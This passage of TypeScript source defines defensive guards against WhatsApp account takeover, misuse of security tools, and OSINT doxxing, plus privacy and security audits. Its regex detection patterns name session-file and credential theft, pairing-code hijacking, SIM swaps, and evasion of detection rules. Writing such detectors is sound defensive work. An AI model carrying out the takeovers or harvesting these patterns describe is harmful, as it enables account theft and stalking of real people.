// account, and never asks for or logs a code. Honest limit: a proxy
// cannot stop a victim typing a code into a fake page elsewhere, or a
// carrier SIM swap — two-step PIN, linked-device reviews, carrier port
// freeze and never sharing codes are the backstops. Military-grade
// *style* only — not a certification.
export type WhatsAppOptions = {
  mode?: "enforce" | "monitor";
  blockScore?: number;
  allowPaths?: string[];          // own authorised training/support endpoints
  allowResponsePaths?: string[];  // genuine consented exports
  maxDistinctNumbersPerHour?: number;
  maxPhonesPerResponse?: number;
};
export function inspectWhatsAppPayload(text: string):
  { score: number; reasons: string[] } {
  let body = String(text || "").slice(0, 262_144).toLowerCase();
  for (let i = 0; i < 2; i++) {
    try { const d = decodeURIComponent(body.replace(/\+/g, " ")); if (d === body) break; body = d; }
    catch { body = body.replace(/\+/g, " "); break; }
  }
  const reasons: string[] = []; let score = 0;
  const hit = (pattern: RegExp, points: number, reason: string) => {
    if (pattern.test(body)) { score += points; reasons.push(reason); }
  };
  hit(/\bwhatsapp\s*ghost\b|\bwhatsappghost\b[^.\n]{0,80}\b(?:install|generator|tool|hack|pair|code|ban|spam)\b/,
    95, "WhatsAppGhost-style takeover toolkit");
  hit(/\b(?:pairing\s+code|link(?:ed)?\s+device|qr\s+code)\b[^.\n]{0,80}\b(?:hijack|steal|trick|victim|their|someone|target|send\s+(?:me|us)|enter\s+(?:the|this|your))\b|\b(?:hijack|take\s*over|steal)\b[^.\n]{0,60}\bwhatsapp\b|\bwhatsapp\b[^.\n]{0,60}\b(?:hijack|takeover|hack(?:ing)?\s+(?:account|number|phone))\b/,
    95, "WhatsApp pairing/linked-device hijack");
  hit(/\b(?:whatsapp\s+)?(?:registration|verification|otp|sms|6[-\s]?digit)\s+code\b[^.\n]{0,80}\b(?:send|share|give|tell|forward|enter|victim|their|steal|intercept|bypass)\b|\b(?:bypass|intercept|steal|guess|brute)\b[^.\n]{0,60}\bwhatsapp\b[^.\n]{0,40}\b(?:code|otp|verification|registration|two[-\s]?step|pin)\b/,
    95, "WhatsApp registration-code theft/bypass");
  hit(/\bsim\s*(?:swap|swapping|jack)\b[^.\n]{0,80}\b(?:whatsapp|number|victim|target|carrier|port)\b|\bport\s+(?:their|victim|target)\s+number\b|\bcarrier\b[^.\n]{0,60}\b(?:swap|port|replace)\b[^.\n]{0,60}\bsim\b/,
    90, "SIM-swap/port-out account takeover");
  hit(/\b(?:fake|clone|phishing)\b[^.\n]{0,60}\bwhatsapp\b[^.\n]{0,60}\b(?:login|verify|verification|pair|qr|code|page|site)\b|\bwhatsapp\b[^.\n]{0,60}\b(?:verify|verification|pairing)\s+(?:page|site|link)\b[^.\n]{0,60}\b(?:enter|code|qr|scan)\b/,
    95, "fake WhatsApp verify/pairing page");
  hit(/\b(?:bulk|mass|check|enumerate|scan|validate)\b[^.\n]{0,60}\bwhatsapp\b[^.\n]{0,60}\b(?:numbers?|accounts?|registered|exists?|online|profile)\b|\bwhatsapp\b[^.\n]{0,60}\b(?:number\s+checker|bulk\s+(?:sender|messag)|spam\s+(?:bot|sender)|ban(?:ner)?\s+tool|unban\s+tool)\b/,
    90, "WhatsApp number enumeration/bulk abuse");
  hit(/\b(?:baileys|whatsapp-web\.js|venom|wppconnect)\b[^.\n]{0,100}\b(?:hijack|steal|session|auth|pair|victim|their|target|spam|bulk)\b|\b(?:creds\.json|auth_info_baileys|whatsapp\s+session\s+(?:file|token|steal))\b/,
    90, "WhatsApp session/auth theft");
  hit(/\b(?:send|share|give)\b[^.\n]{0,50}\b(?:the\s+)?(?:8[-\s]?character\s+)?(?:pairing\s+)?code\b[^.\n]{0,60}\b(?:whatsapp|link|device|verify)\b/,
    85, "pairing-code solicitation");
  if (/\b(?:how\s+(?:do|to|can)|protect\w*|prevent\w*|defend\w*|defen[cs]e|stop|block|detect|audit\s+(?:my|our|your\s+own)|harden\w*|secure\s+(?:my|our)|never\s+share)\b/.test(body) &&
      score < 95) score = Math.min(score, 40);
  return { score: Math.min(score, 100), reasons };
}
export function auditWhatsAppSecurity(input: any):
  { ok: boolean; score: number;
    findings: { severity: "critical" | "high" | "medium"; reason: string; fix: string }[] } {
  const text = (typeof input === "string" ? input : JSON.stringify(input ?? {}))
    .toLowerCase().slice(0, 262_144);
  const findings: { severity: "critical" | "high" | "medium"; reason: string; fix: string }[] = [];
  const exposed = (pattern: RegExp, severity: "critical" | "high" | "medium", reason: string, fix: string) => {
    if (pattern.test(text)) findings.push({ severity, reason, fix });
  };
  exposed(/two[-\s]?step\s+(?:verification\s+)?(?:off|disabled|not\s+(?:set|enabled))|no\s+(?:whatsapp\s+)?(?:pin|two[-\s]?step)/,
    "critical", "WhatsApp two-step verification PIN off",
    "Turn on two-step verification with a PIN only you know + recovery email");
  exposed(/(?<!never\s)share\s+(?:the\s+)?(?:code|pairing|otp)|codes?\s+(?:shared|given)\s+to\s+(?:support|anyone)|support\s+(?:asks|asked)\s+for\s+(?:the\s+)?code/,
    "critical", "codes shared with others — WhatsApp/support never need your code",
    "Never share registration/pairing codes with anyone, including 'support'");
  exposed(/linked\s+devices?\s+(?:unknown|never\s+(?:checked|reviewed))|unknown\s+(?:linked\s+)?device/,
    "critical", "unknown/unreviewed linked devices",
    "Review Linked Devices now, log out anything unknown, re-check after any scare");
  exposed(/sim\s+(?:no\s+pin|pin\s+off)|no\s+(?:carrier|port|sim)\s+(?:pin|freeze|lock)|port\s+freeze\s+off/,
    "high", "no carrier PIN/port freeze — SIM swap risk",
    "Carrier account PIN + port/SIM-change freeze; SIM PIN on the phone");
  exposed(/backups?\s+(?:unencrypted|not\s+encrypted)|cloud\s+backup\s+without\s+(?:encryption|password)/,
    "high", "unencrypted chat backups",
    "End-to-end encrypted backups with a strong password you store safely");
  exposed(/profile\s+photo\s+(?:public|everyone)|last\s+seen\s+(?:public|everyone)|about\s+(?:public|everyone)/,
    "medium", "profile/last-seen public — enumeration/impersonation fodder",
    "Privacy: photo/about/last-seen to contacts (or nobody), groups to contacts");
  exposed(/screen\s+lock\s+(?:off|disabled)|no\s+(?:phone|screen)\s+lock|whatsapp\s+(?:app\s+)?lock\s+off/,
    "high", "no phone/app screen lock",
    "Phone lock + WhatsApp fingerprint/face lock; auto-lock quickly");
  const missing = (present: RegExp, severity: "high" | "medium", reason: string, fix: string) => {
    if (!present.test(text)) findings.push({ severity, reason, fix });
  };
  missing(/two[-\s]?step|registration\s+lock/, "high",
    "no two-step verification mentioned", "Enable two-step PIN + recovery email");
  missing(/linked\s+devices?\s+(?:review|checked|audit)|log\s+out\s+unknown/, "high",
    "no linked-device review mentioned", "Review Linked Devices regularly; log out unknowns");
  missing(/carrier\s+(?:pin|freeze)|port\s+freeze|sim\s+pin/, "high",
    "no carrier PIN/port freeze mentioned", "Carrier PIN + port/SIM freeze against SIM swap");
  missing(/never\s+share\s+(?:codes?|otp)|codes?\s+never\s+shared/, "high",
    "no never-share-codes rule mentioned", "Teach: registration/pairing codes are never shared");
  missing(/encrypted\s+backups?|backup\s+encryption/, "medium",
    "no encrypted backups mentioned", "End-to-end encrypted backups on");
  missing(/screen\s+lock|app\s+lock|fingerprint\s+lock|face\s+lock/, "medium",
    "no screen/app lock mentioned", "Phone + WhatsApp app lock on");
  const score = Math.min(100, findings.reduce((s, f) =>
    s + (f.severity === "critical" ? 30 : f.severity === "high" ? 18 : 8), 0));
  return { ok: !findings.some((f) => f.severity !== "medium"), score, findings };
}
export class WhatsAppGuard {
  private options: WhatsAppOptions;
  private alert: Alert;
  private counts = { allowed: 0, denied: 0, responseBlocked: 0 };
  private numbers = new Map<string, Map<string, number>>();
  constructor(options: WhatsAppOptions = {},
    alert: Alert = (m) => console.warn("[whatsapp]", m)) {
    this.options = options; this.alert = alert;
  }
  stats() { return { ...this.counts }; }
  private allowedPath(path: string, prefixes?: string[]): boolean {
    return (prefixes ?? []).some((prefix) => path.startsWith(normalizePath(prefix)));
  }
  decide(input: { ip?: string; path?: string; query?: string;
      bodyText?: string; headers?: Record<string, any> }):
    { allow: boolean; status?: number; score: number; reasons: string[] } {
    const path = normalizePath(input.path ?? "/");
    if (this.allowedPath(path, this.options.allowPaths)) {
      this.counts.allowed++; return { allow: true, score: 0, reasons: [] };
    }
    const ua = String(input.headers?.["user-agent"] ?? "");
    const text = [input.query ?? "", input.bodyText ?? "", ua].join("\n");
    const attack = inspectWhatsAppPayload(text);
    const reasons = [...attack.reasons]; let score = attack.score;
    if (/whatsappghost/i.test(ua)) { score = Math.max(score, 90); reasons.push("WhatsAppGhost user-agent"); }
    // Enumeration cap: many distinct numbers probed from one source.
    const ip = input.ip ?? "?";
    const found = text.match(/\+?\d[\d\s-]{7,}\d/g) ?? [];
    if (found.length) {
      const now = Date.now();
      let seen = this.numbers.get(ip);
      if (!seen) { seen = new Map(); this.numbers.set(ip, seen); }
      for (const [h, ts] of seen) if (now - ts > 3_600_000) seen.delete(h);
      for (const raw of found) {
        const digits = raw.replace(/\D/g, "");
        if (digits.length >= 8 && digits.length <= 15)
          seen.set(createHash("sha256").update(digits).digest("hex").slice(0, 12), now);
      }
      if (seen.size > (this.options.maxDistinctNumbersPerHour ?? 20)) {
        score = Math.max(score, 90);
        reasons.push(`WhatsApp number enumeration (${seen.size} distinct numbers/hour)`);
      }
    }
    const blockScore = this.options.blockScore ?? 55;
    if (score < blockScore) { this.counts.allowed++; return { allow: true, score, reasons }; }
    this.counts.denied++;
    this.alert(`WHATSAPP GUARD blocked ${path} from ${ip} (score ${score}): ${reasons.join("; ")}`);
    return { allow: this.options.mode === "monitor", status: 403, score, reasons };
  }
  decideResponse(input: { path?: string; bodyText: string }):
    { block: boolean; reasons: string[] } {
    const path = normalizePath(input.path ?? "/");
    if (this.allowedPath(path, this.options.allowResponsePaths)) return { block: false, reasons: [] };
    const reasons: string[] = [];
    const body = input.bodyText;
    if (/creds\.json|auth_info_baileys|whatsapp\s+session\s+(?:token|file)|"noiseKey"|"signedIdentityKey"/i.test(body))
      reasons.push("WhatsApp session/auth material in response");
    if (/pairing\s+code\s*[:=]\s*[A-Z0-9]{4}[-\s]?[A-Z0-9]{4}/i.test(body))
      reasons.push("WhatsApp pairing code in response");
    if (/whatsapp[^.\n]{0,60}(?:registration|verification)\s+code\s*[:=]?\s*\d{3}[-\s]?\d{3}/i.test(body))
      reasons.push("WhatsApp registration code in response");
    const phones = new Set((body.match(/\+?\d[\d\s-]{7,}\d/g) ?? [])
      .map((x) => x.replace(/\D/g, "")).filter((d) => d.length >= 8 && d.length <= 15));
    if (phones.size > (this.options.maxPhonesPerResponse ?? 10))
      reasons.push(`bulk phone numbers in response (${phones.size})`);
    const attack = inspectWhatsAppPayload(body);
    if (attack.score >= (this.options.blockScore ?? 55))
      reasons.push("WhatsApp takeover pattern in response: " + attack.reasons.slice(0, 3).join("; "));
    if (!reasons.length) return { block: false, reasons };
    this.counts.responseBlocked++;
    const hash = createHash("sha256").update(body).digest("hex").slice(0, 12);
    this.alert(`WHATSAPP GUARD response ${this.options.mode === "monitor" ? "(monitor) would block" : "blocked"} ${path}: ${reasons.join("; ")} (body sha256:${hash})`);
    return { block: this.options.mode !== "monitor", reasons };
  }
}


// ===== DEFENCE TOOLS GUARD (Vulhub/capa/CyberChef/mitmproxy/TruffleHog/
// PayloadsAllTheThings/Web Check/Sigma/SysReptor/Exegol defence) =====
// These ten are mostly defender/testing tools; the danger is misuse:
// vulnerable labs exposed, secrets pasted into hosted decoders or harvested
// from other people's repos, payload catalogues pointed at a target,
// detection rules evaded/disabled, pentest reports leaked, and standardised
// attack containers aimed at systems you do not own. This layer blocks
// those abuse patterns for your own site, blocks lab/report/secret leaks
// in responses, and audits your own lab hygiene. It never runs a lab,
// scans, intercepts, harvests secrets, evades detection or attacks anyone.
// Honest limit: pattern defence-in-depth — isolation, authorisation,
// least privilege, protected evidence and secret rotation are backstops.
// Military-grade *style* only — not a certification.
export type DefenceToolsOptions = {
  mode?: "enforce" | "monitor";
  blockScore?: number;
  allowPaths?: string[];          // own authorised lab/training endpoints
  allowResponsePaths?: string[];  // genuine consented lab/report exports
  maxFindingsPerResponse?: number;
};
export function inspectDefenceToolsPayload(text: string):
  { score: number; reasons: string[] } {
  let body = String(text || "").slice(0, 262_144).toLowerCase();
  for (let i = 0; i < 2; i++) {
    try { const d = decodeURIComponent(body.replace(/\+/g, " ")); if (d === body) break; body = d; }
    catch { body = body.replace(/\+/g, " "); break; }
  }
  const reasons: string[] = []; let score = 0;
  const hit = (pattern: RegExp, points: number, reason: string) => {
    if (pattern.test(body)) { score += points; reasons.push(reason); }
  };
  hit(/\bvulhub\b[^.\n]{0,100}\b(?:exploit|attack|target|expose[ds]?|public|internet|production|against|victim)\b|\b(?:expose|publish|open)\b[^.\n]{0,60}\bvulhub\b|\bvulnerable\s+(?:lab|environment|docker)\b[^.\n]{0,80}\b(?:internet|public|production|exposed)\b/,
    90, "Vulhub vulnerable lab exposed/aimed at a target");
  hit(/\bcapa\b[^.\n]{0,100}\b(?:evade|evasion|undetect\w*|bypass|hide|pack|obfuscat\w*)\b[^.\n]{0,60}\b(?:malware|detection|antivirus|edr|rules?)?\b|\bmake\s+(?:the\s+)?malware\s+undetect\w*\b[^.\n]{0,60}\bcapa\b/,
    90, "capa used to make malware evade detection");
  hit(/\bcyberchef\b[^.\n]{0,100}\b(?:paste|decode|decrypt|recipe)\b[^.\n]{0,80}\b(?:secret|credential|password|token|stolen|exfil\w*|payload|private\s+key)\b|\bpaste\b[^.\n]{0,60}\b(?:secret|credential|password|token)\b[^.\n]{0,60}\bcyberchef\b/,
    90, "CyberChef secret/stolen-data decoding abuse");
  hit(/\bmitmproxy\b[^.\n]{0,100}\b(?:intercept|spy|sniff|strip|victim|their|target|users?)\b|\b(?:intercept|ssl\s*strip|tls\s*strip)\b[^.\n]{0,60}\b(?:their|victim|target|users?|traffic)\b[^.\n]{0,60}\bmitmproxy\b/,
    90, "mitmproxy interception of other people's traffic");
  hit(/\btrufflehog\b[^.\n]{0,100}\b(?:their|other|victim|target|steal|harvest|verified\s+secrets?|use\s+the\s+(?:key|secret|credential))\b|\b(?:harvest|steal|collect)\b[^.\n]{0,60}\bverified\s+secrets?\b/,
    95, "TruffleHog secret harvesting from others");
  hit(/\bpayloads\s*all\s*the\s*things\b|\bpayloadsallthethings\b/,
    60, "PayloadsAllTheThings payload catalogue");
  hit(/\b(?:payloads?\s*all\s*the\s*things|payloadsallthethings)\b[^.\n]{0,100}\b(?:attack|bypass|inject|exploit|target|victim|waf|their\s+site)\b|\bcopy\s+(?:a\s+)?payload\b[^.\n]{0,80}\b(?:bypass|attack|inject|target)\b/,
    95, "payload catalogue aimed at a target/WAF bypass");
  hit(/\bweb[-\s]?check\b[^.\n]{0,100}\b(?:scan|recon|target|their|victim|fingerprint|enumerate)\b|\b(?:scan|recon|fingerprint)\b[^.\n]{0,60}\b(?:their|target|victim)\s+(?:site|website|domain)\b[^.\n]{0,60}\bweb[-\s]?check\b/,
    90, "Web Check recon against someone else's site");
  hit(/\bsigma\b[^.\n]{0,100}\b(?:evade|evasion|bypass|disable|delete|blind|avoid\s+detection)\b[^.\n]{0,60}\b(?:rules?|detection|siem|alerts?)?\b|\b(?:disable|delete|blind)\b[^.\n]{0,60}\b(?:sigma|siem|detection)\s+(?:rules?|alerts?)\b/,
    95, "Sigma detection evasion/disabling");
  hit(/\bsysreptor\b[^.\n]{0,100}\b(?:steal|leak|exfil\w*|dump|share|publish|their|victim)\b|\b(?:steal|leak|exfil\w*|dump)\b[^.\n]{0,80}\b(?:pentest|penetration\s+test|sysreptor)\s+(?:report|findings?)\b/,
    95, "SysReptor/pentest report theft or leak");
  hit(/\bexegol\b[^.\n]{0,100}\b(?:attack|exploit|target|victim|their|against|production)\b|\battack\b[^.\n]{0,60}\bexegol\b/,
    90, "Exegol attack container aimed at a target");
  if (/\b(?:how\s+(?:do|to|can)|protect\w*|prevent\w*|defend\w*|defen[cs]e|stop|block|detect|audit\s+(?:my|our|your\s+own)|harden\w*|secure\s+(?:my|our)|authorised|authorized|isolated\s+lab|own\s+(?:site|lab|repo|app))\b/.test(body) &&
      score < 95) score = Math.min(score, 40);
  return { score: Math.min(score, 100), reasons };
}
export function auditDefenceTools(input: any):
  { ok: boolean; score: number;
    findings: { severity: "critical" | "high" | "medium"; reason: string; fix: string }[] } {
  const text = (typeof input === "string" ? input : JSON.stringify(input ?? {}))
    .toLowerCase().slice(0, 262_144);
  const findings: { severity: "critical" | "high" | "medium"; reason: string; fix: string }[] = [];
  const exposed = (pattern: RegExp, severity: "critical" | "high" | "medium", reason: string, fix: string) => {
    if (pattern.test(text)) findings.push({ severity, reason, fix });
  };
  exposed(/vulhub[^.\n]{0,60}(?:internet|public|exposed|production)|(?:lab|vulnerable\s+environment)[^.\n]{0,60}(?:internet|public|production\s+network)/,
    "critical", "vulnerable lab reachable from internet/production",
    "Isolated lab only: no production route, no public ports, snapshot + teardown");
  exposed(/paste[^.\n]{0,60}(?:secrets?|credentials?|tokens?)[^.\n]{0,60}(?:hosted|online|cyberchef)|hosted\s+cyberchef[^.\n]{0,60}(?:secrets?|credentials?)/,
    "critical", "secrets pasted into hosted CyberChef/decoder",
    "Local CyberChef only; never paste secrets, credentials or private logs");
  exposed(/(?:pentest|sysreptor|penetration\s+test)\s+reports?\s+(?:public|shared\s+openly|unencrypted|no\s+access\s+control)/,
    "critical", "pentest reports not access-controlled",
    "SysReptor/reports encrypted, least-privilege access, retention + audit");
  exposed(/sigma\s+rules?\s+(?:disabled|deleted|off)|detection\s+rules?\s+(?:disabled|off)|siem\s+(?:blind|disabled)/,
    "critical", "Sigma/SIEM detection disabled",
    "Sigma rules tuned, tested for false positives, changes reviewed + alerted");
  exposed(/verified\s+secrets?\s+(?:not\s+rotated|kept|ignored)|leaked\s+secrets?\s+(?:not\s+rotated|just\s+deleted)/,
    "critical", "exposed secrets not revoked/rotated",
    "Revoke + rotate every exposed secret; deleting the commit is not enough");
  exposed(/exegol[^.\n]{0,60}(?:production|everyday|main\s+machine|shared\s+network)/,
    "high", "Exegol/testing container on production/everyday network",
    "Exegol isolated, authorised scope only, updated, controlled egress");
  exposed(/mitmproxy[^.\n]{0,60}(?:ca\s+(?:key|cert)[^.\n]{0,40}(?:shared|public)|captures?\s+(?:kept\s+forever|shared))/,
    "high", "mitmproxy CA/captures poorly protected",
    "Protect interception CA + captures, minimise, short retention, own apps only");
  const missing = (present: RegExp, severity: "high" | "medium", reason: string, fix: string) => {
    if (!present.test(text)) findings.push({ severity, reason, fix });
  };
  missing(/isolated\s+lab|lab\s+isolation|no\s+production/, "high",
    "no lab isolation mentioned", "Vulhub/Exegol isolated from production + internet");
  missing(/local\s+cyberchef|never\s+paste\s+secrets?/, "high",
    "no local-only CyberChef rule mentioned", "Local CyberChef; never paste secrets/credentials");
  missing(/(?:rotate|revoke)[^.\n]{0,40}secrets?|trufflehog[^.\n]{0,40}(?:ci|pre[-\s]?commit)/, "high",
    "no secret rotation/scanning mentioned", "TruffleHog in CI/pre-commit + revoke/rotate leaks");
  missing(/sigma[^.\n]{0,60}(?:tuned|tested|siem)/, "medium",
    "no Sigma tuning/testing mentioned", "Sigma rules tuned to local telemetry + tested");
  missing(/(?:sysreptor|reports?)[^.\n]{0,60}(?:access[-\s]?control|encrypted|least[-\s]?privilege)/, "high",
    "no report access control mentioned", "Pentest reports encrypted + least-privilege");
  missing(/authorised\s+scope|authorized\s+scope|own\s+(?:site|apps?|lab)/, "high",
    "no authorised-scope rule mentioned", "Test only systems you own or are authorised for");
  missing(/capa[^.\n]{0,60}(?:corroborat|triage)|corroborat\w*[^.\n]{0,40}capa/, "medium",
    "no capa corroboration mentioned", "capa capabilities corroborated, not proof alone");
  const score = Math.min(100, findings.reduce((s, f) =>
    s + (f.severity === "critical" ? 30 : f.severity === "high" ? 18 : 8), 0));
  return { ok: !findings.some((f) => f.severity !== "medium"), score, findings };
}
export class DefenceToolsGuard {
  private options: DefenceToolsOptions;
  private alert: Alert;
  private counts = { allowed: 0, denied: 0, responseBlocked: 0 };
  constructor(options: DefenceToolsOptions = {},
    alert: Alert = (m) => console.warn("[defence-tools]", m)) {
    this.options = options; this.alert = alert;
  }
  stats() { return { ...this.counts }; }
  private allowedPath(path: string, prefixes?: string[]): boolean {
    return (prefixes ?? []).some((prefix) => path.startsWith(normalizePath(prefix)));
  }
  decide(input: { ip?: string; path?: string; query?: string;
      bodyText?: string; headers?: Record<string, any> }):
    { allow: boolean; status?: number; score: number; reasons: string[] } {
    const path = normalizePath(input.path ?? "/");
    if (this.allowedPath(path, this.options.allowPaths)) {
      this.counts.allowed++; return { allow: true, score: 0, reasons: [] };
    }
    const ua = String(input.headers?.["user-agent"] ?? "");
    const text = [input.query ?? "", input.bodyText ?? "", ua].join("\n");
    const attack = inspectDefenceToolsPayload(text);
    const reasons = [...attack.reasons]; let score = attack.score;
    if (/trufflehog|exegol|sysreptor|vulhub|payloadsallthethings/i.test(ua)) {
      score = Math.max(score, 90); reasons.push("defence-tool abuse user-agent");
    }
    const blockScore = this.options.blockScore ?? 55;
    if (score < blockScore) { this.counts.allowed++; return { allow: true, score, reasons }; }
    this.counts.denied++;
    this.alert(`DEFENCE TOOLS GUARD blocked ${path} from ${input.ip ?? "?"} (score ${score}): ${reasons.join("; ")}`);
    return { allow: this.options.mode === "monitor", status: 403, score, reasons };
  }
  decideResponse(input: { path?: string; bodyText: string }):
    { block: boolean; reasons: string[] } {
    const path = normalizePath(input.path ?? "/");
    if (this.allowedPath(path, this.options.allowResponsePaths)) return { block: false, reasons: [] };
    const reasons: string[] = [];
    const body = input.bodyText;
    if (/(?:sysreptor|penetration\s+test|pentest)\s+(?:report|findings?)[^.\n]{0,160}\b(?:critical|high|vulnerabilit\w*|exploit|finding)/i.test(body))
      reasons.push("pentest/SysReptor report findings in response");
    if (/trufflehog[^.\n]{0,100}\bverified\b|verified\s+secret\s*[:=]/i.test(body))
      reasons.push("TruffleHog verified-secret result in response");
    if (/\bvulhub\b[^.\n]{0,100}\b(?:docker-compose|exposed|public|internet)\b/i.test(body))
      reasons.push("exposed Vulhub lab details in response");
    if (/\bweb[-\s]?check\b[^.\n]{0,160}\b(?:dns|tls|headers?|technolog\w*|recon)\b/i.test(body) &&
        (body.match(/\b(?:dns|tls|header|server|technology)\b/gi) ?? []).length >= 4)
      reasons.push("Web Check recon report in response");
    if (/\bexegol\b[^.\n]{0,100}\b(?:workspace|credentials?|password|token|private\s+key)\b/i.test(body))
      reasons.push("Exegol workspace/credential material in response");
    const findings = (body.match(/\b(?:finding|capability|vulnerabilit\w*|sigma\s+rule)\s*[:#]/gi) ?? []).length;
    if (findings > (this.options.maxFindingsPerResponse ?? 20))
      reasons.push(`bulk lab/detection findings in response (${findings})`);
    const attack = inspectDefenceToolsPayload(body);
    if (attack.score >= (this.options.blockScore ?? 55))
      reasons.push("defence-tool abuse pattern in response: " + attack.reasons.slice(0, 3).join("; "));
    if (!reasons.length) return { block: false, reasons };
    this.counts.responseBlocked++;
    const hash = createHash("sha256").update(body).digest("hex").slice(0, 12);
    this.alert(`DEFENCE TOOLS GUARD response ${this.options.mode === "monitor" ? "(monitor) would block" : "blocked"} ${path}: ${reasons.join("; ")} (body sha256:${hash})`);
    return { block: this.options.mode !== "monitor", reasons };
  }
}

// ===== BLACKTRACE GUARD: OSINT tracing defence + user privacy audit =====
// BlackTrace-style OSINT tools stitch a username/email/phone/IP/domain
// into an identity graph: linked accounts, breach records, locations,
// photos, family/workplace and contact details. Used on other people
// that is doxxing/stalking fuel. This layer blocks tracing/harvesting
// patterns aimed at your site/users, blocks identity-graph and bulk
// personal-data leaks in responses, caps identity probing per source,
// and audits a user's own privacy footprint settings with fixes. It
// never traces, looks up or profiles anyone. Honest limit: data already
// held by brokers/platforms cannot be recalled by a proxy — minimising
// what you publish, unique usernames/emails, passkeys, broker opt-outs
// and platform privacy settings are the backstops.
export type BlackTraceOptions = {
  mode?: "enforce" | "monitor";
  blockScore?: number;
  allowPaths?: string[];            // own consented privacy-audit endpoints
  allowResponsePaths?: string[];    // genuine consented user-data exports
  maxDistinctIdentitiesPerHour?: number;
  maxIdentitiesPerResponse?: number;
};
export function inspectBlackTracePayload(text: string):
  { score: number; reasons: string[] } {
  let body = String(text || "").slice(0, 262_144).toLowerCase();
  for (let i = 0; i < 2; i++) {
    try { const d = decodeURIComponent(body.replace(/\+/g, " ")); if (d === body) break; body = d; }
    catch { body = body.replace(/\+/g, " "); break; }
  }
  const reasons: string[] = []; let score = 0;
  const hit = (pattern: RegExp, points: number, reason: string) => {
    if (pattern.test(body)) { score += points; reasons.push(reason); }
  };
  hit(/\bblack[\s_-]?trace\b[^.\n]{0,100}\b(?:trace|track|find|lookup|profile|dox|stalk|target|victim|their|username|email|phone|ip)\b|\b(?:trace|track|dox|stalk)\b[^.\n]{0,60}\bblack[\s_-]?trace\b/,
    95, "BlackTrace-style OSINT tracing of a person");
  hit(/\b(?:trace|track|profile|dox|stalk|identify|unmask|deanon\w*)\b[^.\n]{0,80}\b(?:username|email|phone|ip\s+address|person|user|victim|target|their\s+(?:account|identity|location|address))\b/,
    90, "identity tracing/unmasking request");
  hit(/\b(?:find|get|lookup|reverse[-\s]?lookup|search)\b[^.\n]{0,80}\b(?:home\s+address|exact\s+location|live\s+location|family\s+members?|workplace|employer|relatives?|phone\s+number|personal\s+email)\b[^.\n]{0,60}\b(?:username|email|phone|ip|person|victim|target|their)?\b/,
    90, "personal detail harvesting (address/location/family/work)");
  hit(/\b(?:breach|leaked\s+(?:records?|database|credentials?|passwords|data)|combo\s*list|dehashed|snusbase|intelx|leakcheck)\b[^.\n]{0,80}\b(?:password|credential|email|username|victim|target|their|dump|lookup|search)\b|\bsearch\b[^.\n]{0,60}\bbreach(?:es)?\b[^.\n]{0,60}\b(?:password|credential|victim|target)\b/,
    95, "breach-record credential harvesting");
  hit(/\b(?:linked\s+accounts?|account\s+linkage|identity\s+graph|social\s+graph|username\s+(?:reuse|across|on\s+all)|same\s+username)\b[^.\n]{0,80}\b(?:find|trace|map|list|victim|target|their|person)?\b/,
    85, "linked-account/identity-graph mapping");
  hit(/\b(?:facial\s+recognition|face\s+search|reverse\s+image|pimeyes|clearview)\b[^.\n]{0,80}\b(?:identify|find|trace|who|person|victim|target|their)\b/,
    95, "face/reverse-image identification of a person");
  hit(/\b(?:data\s+broker|people\s+search|spokeo|beenverified|truepeoplesearch|fastpeoplesearch|whitepages)\b[^.\n]{0,80}\b(?:lookup|search|find|address|phone|relatives?|victim|target|their)\b/,
    85, "data-broker/people-search harvesting");
  hit(/\b(?:osint|recon)\b[^.\n]{0,60}\b(?:victim|target|person|employee|their\s+(?:account|identity|family|address))\b|\b(?:dox{1,2}ing|dox\s+drop|publish\s+(?:their|his|her)\s+(?:address|phone|location))\b/,
    95, "OSINT doxxing/stalking pattern");
  if (/\b(?:how\s+(?:do|to|can)|protect\w*|prevent\w*|defend\w*|defen[cs]e|stop|block|privacy\s+audit|audit\s+(?:my|our|your\s+own)|my\s+own\s+(?:privacy|footprint|username|email)|consent|opt[-\s]?out|remove\s+my\s+(?:data|listing))\b/.test(body) &&
      !/\b(?:victim|target|their|home\s+address|exact\s+location|live\s+location)\b/.test(body))
    score = Math.min(score, 40);
  return { score: Math.min(score, 100), reasons };
}
export function auditUserPrivacy(input: any):
  { ok: boolean; score: number;
    findings: { severity: "critical" | "high" | "medium"; reason: string; fix: string }[] } {
  const text = (typeof input === "string" ? input : JSON.stringify(input ?? {}))
    .toLowerCase().slice(0, 262_144);
  const findings: { severity: "critical" | "high" | "medium"; reason: string; fix: string }[] = [];
  const exposed = (pattern: RegExp, severity: "critical" | "high" | "medium", reason: string, fix: string) => {
    if (pattern.test(text)) findings.push({ severity, reason, fix });
  };
  exposed(/same\s+username\s+(?:everywhere|all|across)|username\s+reused\s+(?:everywhere|across)/,
    "high", "same username reused everywhere (easy account linkage)",
    "Unique usernames per service; never reuse your main handle on sensitive accounts");
  exposed(/public\s+(?:profile|posts?|photos?|friends?\s+list|followers?)[^.\n]{0,60}(?:address|location|workplace|family|school)|(?:home\s+address|exact\s+location|live\s+location)\s+(?:public|posted|shared)/,
    "critical", "public profile exposes address/location/family/workplace",
    "Private profiles, friends-only posts, no home/work/school location details");
  exposed(/real\s+name\s+(?:and|\+)\s+(?:suburb|city|workplace|employer)|full\s+name\s+public[^.\n]{0,40}(?:work|employer|location)/,
    "high", "real name linked publicly to place/workplace",
    "Separate public handle from real name + workplace/location where possible");
  exposed(/email\s+(?:public|posted|in\s+(?:profile|bio|git\s+commits?))|phone\s+number\s+(?:public|posted|in\s+(?:profile|bio))/,
    "high", "personal email/phone published",
    "Masked/alias email for signups, number discoverability off, never publish personal contacts");
  exposed(/(?:breach|leaked)\s+password\s+(?:reused|still\s+used|not\s+changed)|password\s+reused\s+(?:everywhere|across|all)/,
    "critical", "breached/reused password still in use",
    "Unique password per site in a password manager; rotate breached ones now");
  exposed(/sms[-\s]?only\s+(?:2fa|otp)|no\s+(?:2fa|mfa|passkey)/,
    "high", "weak/no 2FA on key accounts",
    "Passkeys/authenticator 2FA on email, banking, social and cloud accounts");
  exposed(/(?:exif|gps\s+(?:in|on)\s+photos?)[^.\n]{0,40}(?:kept|public|posted|shared|exposed)|original\s+photos?\s+(?:posted|shared)|location\s+tagging\s+on|geotag(?:ging)?\s+(?:on|enabled)/,
    "high", "photo location metadata/tagging exposed",
    "Strip EXIF/GPS, location tagging off, post after leaving, check backgrounds");
  exposed(/data\s+broker\s+listings?\s+(?:kept|ignored)|never\s+(?:opted\s+out|removed)\s+(?:from\s+)?(?:brokers?|people\s+search)/,
    "medium", "data-broker/people-search listings left up",
    "Opt out of people-search/data brokers and re-check quarterly");
